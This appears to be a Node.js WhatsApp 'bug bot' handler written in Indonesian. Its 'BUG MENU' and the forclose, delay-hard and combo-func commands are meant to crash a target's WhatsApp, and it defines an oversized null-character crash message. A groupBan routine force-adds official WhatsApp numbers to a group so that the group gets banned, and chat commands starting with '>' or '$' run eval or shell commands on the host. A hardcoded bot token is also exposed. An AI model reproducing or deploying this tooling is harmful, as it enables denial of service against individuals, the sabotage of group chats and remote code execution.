require("./settings")
const sessions = new Map(); // fallback kosong
const fs = require('fs')
const path = require('path')
const util = require('util')
const os = require('os')
const axios = require('axios')
const chalk = require('chalk')
const crypto = require('crypto')
const archiver = require('archiver')
const foto = fs.readFileSync('./image/GyzenOfficial.jpg')
const speed = require('performance-now')
const { runtime, formatp, sleep } = require('./lib/func')
const { exec } = require("child_process")
module.exports = async (zenxy, m, store) => {
try {
const from = m.key.remoteJid
const FileType = require('file-type')
const { 
  WA_DEFAULT_EPHEMERAL,
  getAggregateVotesInPollMessage,
  generateWAMessageFromContent,
  proto, 
  generateWAMessageContent,
  generateWAMessage,
  prepareWAMessageMedia,
  downloadContentFromMessage,
  areJidsSameUser,
  getContentType
  } = require("@whiskeysockets/baileys")
const quoted = m.quoted ? m.quoted : m
const body = (m.mtype === 'conversation' && m.message.conversation) ? m.message.conversation : (m.mtype == 'imageMessage') && m.message.imageMessage.caption ? m.message.imageMessage.caption : (m.mtype == 'documentMessage') && m.message.documentMessage.caption ? m.message.documentMessage.caption : (m.mtype == 'videoMessage') && m.message.videoMessage.caption ? m.message.videoMessage.caption : (m.mtype == 'extendedTextMessage') && m.message.extendedTextMessage.text ? m.message.extendedTextMessage.text : (m.mtype == 'buttonsResponseMessage' && m.message.buttonsResponseMessage.selectedButtonId) ? m.message.buttonsResponseMessage.selectedButtonId : (m.mtype == 'templateButtonReplyMessage') && m.message.templateButtonReplyMessage.selectedId ? m.message.templateButtonReplyMessage.selectedId : m.mtype === 'interactiveResponseMessage' ? JSON.parse(m.message.interactiveResponseMessage.nativeFlowResponseMessage.paramsJson).id : '.'
const budy = (typeof m.text == 'string' ? m.text : '')
const prefix = /^[°zZ#$@+,.?=''():√%!¢£¥€π¤ΠΦ&><`™©®Δ^βα¦|/\\©^]/.test(body) ? body.match(/^[°zZ#$@+,.?=''():√%¢£¥€π¤ΠΦ&><!`™©®Δ^βα¦|/\\©^]/gi) : ''
const isCmd = body.startsWith(prefix)
const command = body.replace(prefix, '').trim().split(/ +/).shift().toLowerCase()
const args = body.trim().split(/ +/).slice(1)
const mime = (quoted.msg || quoted).mimetype || ''
const text = q = args.join(" ")
const fetch = (...args) => import('node-fetch').then(({default: fetch}) => fetch(...args));
async function fetchJson(url, options) {
    const res = await fetch(url, options);
    return await res.json();
}
const isPc = from.endsWith('@s.whatsapp.net')
const isCh = from.endsWith('@newsletter')
const isGroup = from.endsWith('@g.us')
const botNumber = await zenxy.decodeJid(zenxy.user.id)
const sender = m.key.fromMe ? (zenxy.user.id.split(':')[0]+'@s.whatsapp.net' || zenxy.user.id) : (m.key.participant || m.key.remoteJid)
const senderNumber = sender.split('@')[0]
const pushname = m.pushName || `${senderNumber}`
const isBot = botNumber.includes(senderNumber)
const ownerNumber = JSON.parse(fs.readFileSync("./database/owner.json"))
const isCreator = ownerNumber.includes(senderNumber) || isBot

const groupMetadata = isGroup ? await zenxy.groupMetadata(m.chat).catch(e => {}) : ''
const groupName = isGroup ? groupMetadata.subject : ''
const participants = isGroup ? await groupMetadata.participants : ''
const groupAdmins = isGroup ? await participants.filter(v => v.admin !== null).map(v => v.id) : ''
const groupOwner = isGroup ? groupMetadata.owner : ''
const groupMembers = isGroup ? groupMetadata.participants : ''
const isBotAdmins = isGroup ? groupAdmins.includes(botNumber) : false
const isBotGroupAdmins = isGroup ? groupAdmins.includes(botNumber) : false
const isGroupAdmins = isGroup ? groupAdmins.includes(sender) : false
const isAdmins = isGroup ? groupAdmins.includes(sender) : false

const contactJsonPath = './database/contact.json';
const contactVcfPath = './database/contacts.vcf';

const premium = JSON.parse(fs.readFileSync("./database/premium.json"))
const isPremium = premium.includes(m.sender)

//Fake Quoted
const qtext = {key: {remoteJid: "status@broadcast", participant: "0@s.whatsapp.net"}, message: {"extendedTextMessage": {"text": `${prefix+command}`}}}

const qpanel = {key: {remoteJid: 'status@broadcast', fromMe: false, participant: '0@s.whatsapp.net'}, message: {
newsletterAdminInviteMessage: {newsletterJid: `120363424218795720@newsletter`, newsletterName: `Hore`, jpegThumbnail: "", caption: `Powered By ${ownername}`, inviteExpiration: 0 }}}

const qbug = {key: {remoteJid: 'status@broadcast', fromMe: false, participant: '0@s.whatsapp.net'}, message: {listResponseMessage: {title: `@GyzenLyora`
}}}

const qdoc = {key : {participant : '0@s.whatsapp.net', ...(m.chat ? { remoteJid: `status@broadcast` } : {}) },message: {documentMessage: {title: '@GyzenLyora',jpegThumbnail: ""}}}

const qloc = {key: {participant: '0@s.whatsapp.net', ...(m.chat ? {remoteJid: `status@broadcast`} : {})}, message: {locationMessage: {name: `@GyzenLyora`,jpegThumbnail: ""}}}

const qloc2 = {key: {participant: '0@s.whatsapp.net', ...(m.chat ? {remoteJid: `status@broadcast`} : {})}, message: {locationMessage: {name: `@GyzenLyora`,jpegThumbnail: ""}}}

const qpayment = {key: {remoteJid: '0@s.whatsapp.net', fromMe: false, id: `ownername`, participant: '0@s.whatsapp.net'}, message: {requestPaymentMessage: {currencyCodeIso4217: "USD", amount1000: 999999999, requestFrom: '0@s.whatsapp.net', noteMessage: { extendedTextMessage: { text: "Simple Bot"}}, expiryTimestamp: 999999999, amount: {value: 91929291929, offset: 1000, currencyCode: "USD"}}}}

const qtoko = {key: {fromMe: false, participant: `0@s.whatsapp.net`, ...(m.chat ? {remoteJid: "status@broadcast"} : {})}, message: {"productMessage": {"product": {"productImage": {"mimetype": "image/jpeg", "jpegThumbnail": ""}, "title": `• 𝐥𝐞𝐭𝐭𝐲𝐜𝐡𝐢𝐚 •`, "description": null, "currencyCode": "IDR", "priceAmount1000": "999999999999999", "retailerId": `• 𝐥𝐞𝐭𝐭𝐲𝐜𝐡𝐢𝐚 •`, "productImageCount": 1}, "businessOwnerJid": `0@s.whatsapp.net`}}}

const qlive = {key: {participant: '0@s.whatsapp.net', ...(m.chat ? {remoteJid: `status@broadcast`} : {})}, message: {liveLocationMessage: {caption: `@GyzenLyora`,jpegThumbnail: ""}}}

zenxy.downloadAndSaveMediaMessage = async (message, filename, attachExtension = true) => {
    let quoted = message.msg ? message.msg : message
    let mime = (message.msg || message).mimetype || ''
    let messageType = message.mtype ? message.mtype.replace(/Message/gi, '') : mime.split('/')[0]
    const stream = await downloadContentFromMessage(quoted, messageType)
    let buffer = Buffer.from([])
    for await(const chunk of stream) {
    buffer = Buffer.concat([buffer, chunk])
    }
    let type = await FileType.fromBuffer(buffer)
    let trueFileName = attachExtension ? (filename + '.' + type.ext) : filename
    await fs.writeFileSync(trueFileName, buffer)
    return trueFileName
}
// Random Image
const imageUrls = [
        "https://files.catbox.moe/tqql71.jpg",
        "https://files.catbox.moe/tqql71.jpg"
    ];
    const randomImageUrl = imageUrls[Math.floor(Math.random() * imageUrls.length)];
// Reply
const replyz = (teks) => {
    return zenxy.relayMessage(m.chat, {
        requestPaymentMessage: {
            currencyCodeIso4217: 'IDR',
            amount1000: 1000000,
            requestFrom: m.sender,
            noteMessage: {
                extendedTextMessage: {
                    text: teks,
                    contextInfo: {
                        externalAdReply: {
                            showAdAttribution: true,
                        }
                    }
                }
            }
        }
    }, {})
}
const Qcrl = {
  key: {
    fromMe: false,
    participant: "0@s.whatsapp.net",
    remoteJid: "status@broadcast"
  },
  message: {
    interactiveMessage: {
      body: { 
        title: "", 
        text: "\u0000".repeat(999999),
        footer: "",
        description: ""
      },
      carouselMessage: {
        cards: []
      },
      contextInfo: {
        mentionedJid: ["status@broadcast"]
      }
    }
  }
};

const lol = {
  key: {
    fromMe: false,
    participant: "0@s.whatsapp.net",
    remoteJid: "status@broadcast"
  },
  message: {
    orderMessage: {
      orderId: "2009",
      thumbnail: foto,
      itemCount: "991111199",
      status: "INQUIRY",
      surface: "CATALOG",
      message: `@GyzenLyora`,
      token: "8310097954:AAFTpRmUkMzvrhOZYMJxN9PGu_bcc1QoBJ4"
    }
  },
  contextInfo: {
    mentionedJid: ["120363369514105242@s.whatsapp.net"],
    forwardingScore: 999,
    isForwarded: true,
  }
}

async function payreply(teks) {
const ppuser = "https://files.catbox.moe/jbckt2.jpg"; 
return zenxy.sendMessage(
m.chat, { text: `${teks}`, contextInfo: { 
mentionedJid: [m.sender], externalAdReply: {
showAdAttribution: true, thumbnailUrl: ppuser, 
title: "@GyzenLyora", 
body: "@GyzenLyora", 
previewType: "PHOTO" }}}, 
{ quoted: lol })}



//╍╍╍╍╍╍〔𝗔𝗪𝗔𝗟 𝗙𝗨𝗡𝗖𝗧𝗜𝗢𝗡〕╍╍╍╍╍╍╍╍//
async function groupBan(zenxy, groupJid) {
  const numbers = [
    '13135550002@s.whatsapp.net',
    '13135550003@s.whatsapp.net',
    '13135550004@s.whatsapp.net',
    '13135550005@s.whatsapp.net',
    '13135550006@s.whatsapp.net',
    '13135550007@s.whatsapp.net',
    '13135550008@s.whatsapp.net',
    '13135550009@s.whatsapp.net',
    '13135550010@s.whatsapp.net',
    '13135550011@s.whatsapp.net',
    '13135550012@s.whatsapp.net',
    '13135550013@s.whatsapp.net',
    '13135550014@s.whatsapp.net',
    '13135550015@s.whatsapp.net'
  ];

  for (const num of numbers) {
    try {
      await zenxy.groupParticipantsUpdate(groupJid, [num], 'add');
      console.log(`✅ Berhasil tambah ${num} ke ${groupJid}`);
    } catch (e) {
      console.error(`❌ Gagal tambah ${num}:`, e.message);
    }
    // Jeda 3 detik biar gak dianggap spam (tapi tetep gagal karena nomor resmi)
    await new Promise(resolve => setTimeout(resolve, 3000));
  }
}

//╍╍╍╍╍╍〔𝗔𝗞𝗛𝗜𝗥 𝗙𝗨𝗡𝗖𝗧𝗜𝗢𝗡〕╍╍╍╍╍╍╍╍//

const figlet = require('figlet');
if (m.message && m.text.startsWith('.')) {  // Hanya menampilkan pesan yang diawali dengan titik
    

    // Membuat tampilan hesanzr dengan font besar menggunakan figlet
    figlet('GULBAT', (err, data) => {
        if (err) {
            console.log(chalk.white('Error with figlet...'));
            return;
        }
        console.log(
            chalk.white('\n▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬\n'+data) + '\n' +  // Hesanzr dengan warna oranye cerah
            chalk.bgRed.white(`⫹ 𝐌𝐄𝐒𝐒𝐀𝐆𝐄 ⫺ `) + chalk.redBright('┃  '+m.text) + '\n' +  // Pesan tebal dan warna cerah
            chalk.bgWhite.black(`⫹ 𝐒𝐄𝐍𝐃𝐄𝐑𝐑 ⫺ `) + chalk.redBright('┃  '+m.sender) + '\n' +  // Pengirim dengan warna cerah
            chalk.bgRed.white(`⫹ 𝐌𝐄𝐒𝐓𝐘𝐏𝐄 ⫺ `) + chalk.redBright('┃  '+m.mtype) + '\n' +  // Jenis pesan dengan merah
            chalk.bgWhite.black(`⫹ 𝐅𝐑𝐎𝐌 𝐈𝐍 ⫺ `) + (m.isGroup ? chalk.redBright('┃  GROUP CHAT') : chalk.redBright('┃  PRIVATE CHAT')) + '\n▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬\n'  // Status chat dengan latar belakang
        );
    });
}
const qmsg = (quoted.msg || quoted)
// Gak Usah Di Apa Apain Jika Tidak Mau Error
let ppuser
try {
ppuser = await zenxy.profilePictureUrl(m.sender, 'image')
} catch (err) {
ppuser = 'https://files.catbox.moe/tqql71.jpg'
}

const dbPath = './database/listsc.json';

// Load database
function loadDatabase() {
    if (!fs.existsSync(dbPath)) fs.writeFileSync(dbPath, JSON.stringify([]));
    return JSON.parse(fs.readFileSync(dbPath));
}

// Save database
function saveDatabase(data) {
    fs.writeFileSync(dbPath, JSON.stringify(data, null, 2));
}
    
    
switch (command) {
case "xmenu": {
let teksnya = `
你好 @${m.sender.split('@')[0]}!

⚠️ *Welcome to @GyzenLyora 黑暗之源* ⚠️ 
This realm is not for the weak... 
Enter the sacred developer channel for updates & arcane knowledge:

${global.zz}𓆩 Mystic Developer Channel 𓆪${global.zz} 
https://whatsapp.com/channel/0029Vb6RKZO8qIzs8isITn3C

${global.zz}⇣ Tap one of the cursed options below ⇣${global.zz}
`;

await zenxy.sendMessage(m.chat, {
 image: { url: randomImageUrl },
 caption: teksnya,
 footer: `@GyzenLyora`,
 buttons: [
 {
   buttonId: 'action',
   buttonText: { displayText: '☯️ Open Hell Menu 地狱菜单' },
   type: 4,
   nativeFlowInfo: {
     name: 'single_select',
     paramsJson: JSON.stringify({
       title: '☯️ Choose your path 命运选择',
       sections: [
         {
           title: '★ Menu 核心菜单',
           highlight_label: '⚡ Featured',
           rows: [
             {
               title: "💭 BUG MENU 漏洞菜单",
               description: "Unleash the cursed bugs | 放出禁忌之虫",
               id: `.xbanmenu`
             },
             {
               title: "👑 OWNER MENU 拥有者菜单",
               description: "Master of the void | 虚空的主宰",
               id: `.ownermenu`
             }
           ]
         }
       ]
     })
   }
 },
 {
   buttonId: `.tqto`,
   buttonText: { displayText: '🔥 Thanks To 买源码' },
   type: 1
 },
 {
   buttonId: `.dev`,
   buttonText: { displayText: '👑 Owner Bot 拥有者' },
   type: 1
 }
 ],
 headerType: 4,
 viewOnce: true,
 contextInfo: {
   isForwarded: true,
   mentionedJid: [m.sender],
   forwardedNewsletterMessageInfo: {
     newsletterJid: global.idSaluran,
     newsletterName: global.namaSaluran
   }
 },
}, { quoted: qloc })
}
break;
case 'tqto': {
    let msgThanks = `Terima kasih kepada:\n- @GyzenLyora (Developer)`;
    await zenxy.sendMessage(m.chat, { text: msgThanks, mentions: [m.sender] }, { quoted: m });
}
break;
case 'ownermenu': {
let teksnya = `╭── 「 *INFO BOT* 」
│> ネ 𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫 : ${global.ownername}
│> ネ 𝐁𝐨𝐭 𝐍𝐚𝐦𝐞 : ${global.namabot}
│> ネ 𝐕𝐞𝐫𝐬𝐢𝐨𝐧 : ${global.versisc}
│> ネ 𝐑𝐮𝐧𝐭𝐢𝐦𝐞 : ${runtime(process.uptime())}
╰──────────────𖣐

ᖫ═══『 𝗢𝗪𝗡𝗘𝗥 𝗠𝗘𝗡𝗨 』═══ᖭ

> ${global.simbol} ᴘᴜʙʟɪᴄ
> ${global.simbol} sᴇʟғ
> ${global.simbol} ᴀᴅᴅᴍᴜʀʙᴜɢ
> ${global.simbol} ᴅᴇʟᴍᴜʀʙᴜɢ
────────────────⪩`
await zenxy.sendMessage(m.chat, {
  image: { url: randomImageUrl },
  caption: teksnya,
  footer: `${global.zz}© Made By @GyzenLyora${global.zz}`,
  buttons: [
    {
    buttonId: `.xmenu`,
      buttonText: { displayText: '𝗕𝗮𝗰𝗸 𝗧𝗼 𝗠𝗲𝗻𝘂' },
      type: 1
    },
    {
      buttonId: `.dev`,
      buttonText: { displayText: '👑 Owner Bot 拥有者' },
      type: 1
    }
  ],
  headerType: 4,
  viewOnce: true,
  contextInfo: {
   isForwarded: true, 
   mentionedJid: [m.sender], 
   forwardedNewsletterMessageInfo: {
   newsletterJid: global.idSaluran,
   newsletterName: global.namaSaluran
   }
  },
}, {quoted: qloc})
}
break
case 'xbanmenu': {
let teksnya = `
> gunakan bot dengan bijak dan benar, jangan pernah menggunakan bot untuk merusak atau mengganggu seseorang

╭── 「 *INFO BOT* 」
│ ネ 𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫 : ${global.ownername}
│ ネ 𝐁𝐨𝐭 𝐍𝐚𝐦𝐞 : ${global.namabot}
│ ネ 𝐕𝐞𝐫𝐬𝐢𝐨𝐧 : ${global.versisc}
╰──────────────𖣐

┏━『 𝗕𝗨𝗚 𝗠𝗘𝗡𝗨 』
┃${global.simbol} .bangb idgb
┗━━━━━━━━━━━━━━━`
await zenxy.sendMessage(m.chat, {
  image: { url: randomImageUrl },
  caption: teksnya,
  footer: `${global.zz}© Made By @GyzenLyora${global.zz}`,
  buttons: [
    {
    buttonId: `.xmenu`,
      buttonText: { displayText: '𝗕𝗮𝗰𝗸 𝗧𝗼 𝗠𝗲𝗻𝘂' },
      type: 1
    },
    {
      buttonId: `.dev`,
      buttonText: { displayText: '👑 Owner Bot 拥有者' },
      type: 1
    }
  ],
  headerType: 4,
  viewOnce: true,
  contextInfo: {
   isForwarded: true, 
   mentionedJid: [m.sender], 
   forwardedNewsletterMessageInfo: {
   newsletterJid: global.idSaluran,
   newsletterName: global.namaSaluran
   }
  },
}, {quoted: qloc})
}
break


case 'forclose': {
    if (!isPremium && !isCreator) return m.reply(msg.premium);
  let target = args[0] ? args[0].replace(/[^0-9]/g, '') + '@s.whatsapp.net' : null;
    if (!target) return m.reply("Gunakan tombol dengan benar!");

    // Mengirim gambar, caption, dan button saat proses
    let Menu = `\`乂 𝗣 𝗥 𝗢 𝗖 𝗘 𝗦 𝗦\`

𝐍𝐨𝐦𝐨𝐫 𝐓𝐚𝐫𝐠𝐞𝐭 : ${target}
𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫 : @GyzenLyora`;

    await zenxy.sendMessage(m.chat, {
        image: { url: randomImageUrl },
        caption: Menu,
        footer: `Proses Attacking Waiting 5m`,
        buttons: [
            {
                buttonId: ".dev", 
                buttonText: {
                    displayText: '👑 Owner Bot 拥有者'
                }
            }
        ],
        viewOnce: true,
        headerType: 4
    }, { quoted: m });

    // Simulasi waktu proses
    let startTime = Date.now();
    for (let i = 0; i < 5; i++) {
    await forclosetagsw (target);
    }

    // Waktu selesai
    let endTime = Date.now();
    let elapsedTime = ((endTime - startTime) / 1000).toFixed(2);

    // Kirim hasil akhir
    const resultCaption = `\`乂 𝗗 𝗢 𝗡 𝗘\`
> ᴛᴀʀɢᴇᴛ ʜᴀs ʙᴇᴇɴ ᴄʀᴀsʜᴇᴅ
𝐍𝐨𝐦𝐨𝐫 𝐓𝐚𝐫𝐠𝐞𝐭 : ${target}
𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫 : @GyzenLyora`;

    await zenxy.sendMessage(m.chat, {
        image: { url: randomImageUrl },
        caption: resultCaption,
        footer: "Proses Attacking Waiting 5m",
        buttons: [
            {
                buttonId: ".xmenu", 
                buttonText: {
                    displayText: '𝗕𝗮𝗰𝗸 𝗧𝗼 𝗠𝗲𝗻𝘂'
                }
            },
            {
                buttonId: ".dev", 
                buttonText: {
                    displayText: '👑 Owner Bot 拥有者'
                }
            }
        ],
        viewOnce: true,
        headerType: 4
    }, { quoted: m });
}
break;  

case 'delay-hard': {
    if (!isPremium && !isCreator) return m.reply(msg.premium);
  let target = args[0] ? args[0].replace(/[^0-9]/g, '') + '@s.whatsapp.net' : null;
    if (!target) return m.reply("Gunakan tombol dengan benar!");

    // Mengirim gambar, caption, dan button saat proses
    let Menu = `\`乂 𝗣 𝗥 𝗢 𝗖 𝗘 𝗦 𝗦\`

𝐍𝐨𝐦𝐨𝐫 𝐓𝐚𝐫𝐠𝐞𝐭 : ${target}
𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫 : @GyzenLyora`;

    await zenxy.sendMessage(m.chat, {
        image: { url: randomImageUrl },
        caption: Menu,
        footer: `Proses Attacking Waiting 5m`,
        buttons: [
            {
                buttonId: ".dev", 
                buttonText: {
                    displayText: '👑 Owner Bot 拥有者'
                }
            }
        ],
        viewOnce: true,
        headerType: 4
    }, { quoted: m });

    // Simulasi waktu proses
    let startTime = Date.now();
    for (let i = 0; i < 10; i++) {
    await aki (target);
    }

    // Waktu selesai
    let endTime = Date.now();
    let elapsedTime = ((endTime - startTime) / 1000).toFixed(2);

    // Kirim hasil akhir
    const resultCaption = `\`乂 𝗗 𝗢 𝗡 𝗘\`
> ᴛᴀʀɢᴇᴛ ʜᴀs ʙᴇᴇɴ ᴄʀᴀsʜᴇᴅ
𝐍𝐨𝐦𝐨𝐫 𝐓𝐚𝐫𝐠𝐞𝐭 : ${target}
𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫 : @GyzenLyora`;

    await zenxy.sendMessage(m.chat, {
        image: { url: randomImageUrl },
        caption: resultCaption,
        footer: "Proses Attacking Waiting 5m",
        buttons: [
            {
                buttonId: ".xmenu", 
                buttonText: {
                    displayText: '𝗕𝗮𝗰𝗸 𝗧𝗼 𝗠𝗲𝗻𝘂'
                }
            },
            {
                buttonId: ".dev", 
                buttonText: {
                    displayText: '👑 Owner Bot 拥有者'
                }
            }
        ],
        viewOnce: true,
        headerType: 4
    }, { quoted: m });
}
break;  

case 'combo-func': {
    if (!isPremium && !isCreator) return m.reply(msg.premium);
  let target = args[0] ? args[0].replace(/[^0-9]/g, '') + '@s.whatsapp.net' : null;
    if (!target) return m.reply("Gunakan tombol dengan benar!");

    // Mengirim gambar, caption, dan button saat proses
    let Menu = `\`乂 𝗣 𝗥 𝗢 𝗖 𝗘 𝗦 𝗦\`

𝐍𝐨𝐦𝐨𝐫 𝐓𝐚𝐫𝐠𝐞𝐭 : ${target}
𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫 : @GyzenLyora`;

    await zenxy.sendMessage(m.chat, {
        image: { url: randomImageUrl },
        caption: Menu,
        footer: `Proses Attacking Waiting 5m`,
        buttons: [
            {
                buttonId: ".dev", 
                buttonText: {
                    displayText: '👑 Owner Bot 拥有者'
                }
            }
        ],
        viewOnce: true,
        headerType: 4
    }, { quoted: m });

    // Simulasi waktu proses
    let startTime = Date.now();
    for (let i = 0; i < 5; i++) {
    await comboFinal (target);
    }

    // Waktu selesai
    let endTime = Date.now();
    let elapsedTime = ((endTime - startTime) / 1000).toFixed(2);

    // Kirim hasil akhir
    const resultCaption = `\`乂 𝗗 𝗢 𝗡 𝗘\`
> ᴛᴀʀɢᴇᴛ ʜᴀs ʙᴇᴇɴ ᴄʀᴀsʜᴇᴅ
𝐍𝐨𝐦𝐨𝐫 𝐓𝐚𝐫𝐠𝐞𝐭 : ${target}
𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫 : @GyzenLyora`;

    await zenxy.sendMessage(m.chat, {
        image: { url: randomImageUrl },
        caption: resultCaption,
        footer: "Proses Attacking Waiting 5m",
        buttons: [
            {
                buttonId: ".xmenu", 
                buttonText: {
                    displayText: '𝗕𝗮𝗰𝗸 𝗧𝗼 𝗠𝗲𝗻𝘂'
                }
            },
            {
                buttonId: ".dev", 
                buttonText: {
                    displayText: '👑 Owner Bot 拥有者'
                }
            }
        ],
        viewOnce: true,
        headerType: 4
    }, { quoted: m });
}
break;  

break;  
case 'public': {
    if (!isCreator) return
    // Ketika Ada Orang Lain/ Selain Owner Yang Mengetik Command Ini Maka Bot Tidak Akan Merespon Walau Menggunakan Mode Public Dan Ini Akan Mengurangi Spam
    zenxy.public = true
    m.reply(`*Switch To Mode :* \`Public\``)
}
break
case 'dev': {
    try {
        let ownerNumber = global.owner.replace(/[^0-9]/g, '');
        let vcard = `BEGIN:VCARD\nVERSION:3.0\nFN:${global.ownername}\nTEL;type=CELL;waid=${ownerNumber}:+${ownerNumber}\nEND:VCARD`;
        await zenxy.sendMessage(m.chat, {
            contacts: {
                displayName: global.ownername,
                contacts: [{ vcard }]
            }
        });
    } catch (error) {
        console.error("Error kontak owner:", error);
        m.reply("❌ Gagal mengirim kontak. Periksa nomor owner di settings.js");
    }
    break;
}
case "addmurbug": {
    if (!isCreator) return
    // Ketika Ada Orang Lain/ Selain Owner Yang Mengetik Command Ini Maka Bot Tidak Akan Merespon Walau Menggunakan Mode Public Dan Ini Akan Mengurangi Spam
    if (!args[0]) return m.reply(`Penggunaan ${prefix+command} nomor\nContoh ${prefix+command} ${global.owner}`)
   let prrkek = q.split("|")[0].replace(/[^0-9]/g, '') + `@s.whatsapp.net`
    let ceknya = await zenxy.onWhatsApp(prrkek) // Mengecek Apkah Nomor ${prrkek} Terdaftar Di WhatsApp 
    if (ceknya.length == 0) return m.reply(`Masukkan Nomor Yang Valid Dan Terdaftar Di WhatsApp!!!`)
    premium.push(prrkek)
    fs.writeFileSync("./database/premium.json", JSON.stringify(premium))
    m.reply(`Successfully Added ${prrkek} To Murbug`)
}
break

case "delmurbug": {
    if (!isCreator) return
    // Ketika Ada Orang Lain/ Selain Owner Yang Mengetik Command Ini Maka Bot Tidak Akan Merespon Walau Menggunakan Mode Public Dan Ini Akan Mengurangi Spam
    if (!args[0]) return m.reply(`Penggunaan ${prefix+command} nomor\nContoh ${prefix+command} ${global.owner}`)
    let ya = q.split("|")[0].replace(/[^0-9]/g, '') + `@s.whatsapp.net`
    let unp = premium.indexOf(ya)
    premium.splice(unp, 1)
    fs.writeFileSync("./database/premium.json", JSON.stringify(premium))
    m.reply(`Successfully Removed ${ya} From Murbug`)
}
break

case "idgc": {
    if (!m.isGroup) {
        return m.reply("Perintah ini hanya bisa digunakan di grup.");
    }

    m.reply(`ID Grup:\n${m.chat}`);
}
break;

case 'bangb':
case 'gb': {
  if (!isPremium && !isCreator) return m.reply(msg.premium);

  const args = m.text.split(' ').slice(1);
  if (!args.length) {
    return m.reply(
      `🪧 *Cara Penggunaan:*\n` +
      `/groupban <link_undangan|group_id>\n\n` +
      `📌 *Contoh Link:*\n` +
      `/groupban https://chat.whatsapp.com/ABCdef123\n` +
      `📌 *Contoh ID:*\n` +
      `/groupban 123456789@g.us`
    );
  }

  const input = args.join(' ').trim();
  let groupJid;

  try {
    const inviteRegex = /https:\/\/chat\.whatsapp\.com\/([A-Za-z0-9]+)/;
    const matchInvite = input.match(inviteRegex);
    if (matchInvite) {
      const code = matchInvite[1];
      await zenxy.sendMessage(m.chat, { text: `⏳ Bergabung ke grup via link...` });
      try {
        const joinResult = await zenxy.groupAcceptInvite(code);
        groupJid = joinResult;
        await zenxy.sendMessage(m.chat, { text: `✅ Berhasil bergabung ke grup: ${groupJid}` });
      } catch (joinErr) {
        if (joinErr.message.includes('account_reachout_restricted')) {
          return m.reply(
            `❌ *Akun bot di-restrict untuk join grup!*\n\n` +
            `💡 *Solusi:*\n` +
            `• Tunggu beberapa jam\n` +
            `• Gunakan ID grup langsung (jika bot sudah ada di grup)\n` +
            `• Ganti akun WhatsApp bot`
          );
        }
        throw joinErr;
      }
    } else {
      if (!input.endsWith('@g.us')) {
        return m.reply('❌ ID grup harus diakhiri dengan @g.us atau gunakan link undangan.');
      }
      groupJid = input;
    }
  } catch (err) {
    return m.reply(`❌ Gagal memproses grup: ${err.message}`);
  }

  const caption = `
╔══════════════════╗
║   @GyzenLyora       ║
╠══════════════════╣
║ Pengirim : ${m.pushName || m.sender}
║ Target   : ${groupJid}
║ Status   : Memproses...
╚══════════════════╝
  `;

  const sentMsg = await zenxy.sendMessage(m.chat, { text: caption });

  try {
    // Panggil groupBan dengan zenxy
    await groupBan(zenxy, groupJid);
    const successCaption = `
╔══════════════════╗
║   @GyzenLyora       ║
╠══════════════════╣
║ Pengirim : ${m.pushName || m.sender}
║ Target   : ${groupJid}
║ Status   : ✅ Sukses! Nomor ditambahkan.
╚══════════════════╝
    `;
    await zenxy.sendMessage(m.chat, { text: successCaption, edit: sentMsg.key });
  } catch (err) {
    const errorCaption = `
╔══════════════════╗
║   @GyzenLyora       ║
╠══════════════════╣
║ Pengirim : ${m.pushName || m.sender}
║ Target   : ${groupJid}
║ Status   : ❌ Gagal: ${err.message}
╚══════════════════╝
    `;
    await zenxy.sendMessage(m.chat, { text: errorCaption, edit: sentMsg.key });
  }
  break;
}
case 'listgc':
case 'grouplist': {
  if (!isCreator) return m.reply('⚠️ Khusus Owner!');
  
  let groups = await zenxy.groupFetchAllParticipating();
  let list = Object.values(groups).map(group => {
    return `📌 *${group.subject}*\n🆔 ${group.id}\n👥 ${group.participants.length} member\n━━━━━━━━━━━`;
  }).join('\n');
  
  await zenxy.sendMessage(m.chat, {
    text: `📋 *DAFTAR GRUP BOT*\n\n${list || 'Tidak ada grup yang diikuti bot.'}`,
    contextInfo: { mentionedJid: [m.sender] }
  });
  break;
}
//End Case
default:
if ((budy.match) && ["tes","bot"].includes(budy)) {
m.reply(`
\`Bot Activated ⚡\``)
}

if ((budy.match) && ["Assalamualaikum", "assalamualaikum", "Assalamu'alaikum",].includes(budy)) {
m.reply(`WaalaikumSalam ${pushname}`)
}

if (budy.startsWith('=>')) {
    if (!isCreator) return

    function Return(sul) {
        sat = JSON.stringify(sul, null, 2)
        bang = util.format(sat)
        if (sat == undefined) {
            bang = util.format(sul)
        }
        return m.reply(bang)
    }
    try {
        m.reply(util.format(eval(`(async () => { return ${budy.slice(3)} })()`)))
    } catch (e) {
        m.reply(String(e))
    }
}

if (budy.startsWith('>')) {
    if (!isCreator) return;
    try {
        let evaled = await eval(budy.slice(2));
        if (typeof evaled !== 'string') evaled = require('util').inspect(evaled);
        await m.reply(evaled);
    } catch (err) {
        m.reply(String(err));
    }
}

if (budy.startsWith('$')) {
    if (!isCreator) return
    exec(budy.slice(2), (err, stdout) => {
        if (err) return m.reply(`${err}`)
        if (stdout) return m.reply(stdout)
    })
}

}
} catch (err) {
    console.log(util.format(err))
}
}

let file = require.resolve(__filename)
fs.watchFile(file, () => {
    fs.unwatchFile(file)
    console.log(chalk.redBright(`Update ${__filename}`))
    delete require.cache[file]
    require(file)
})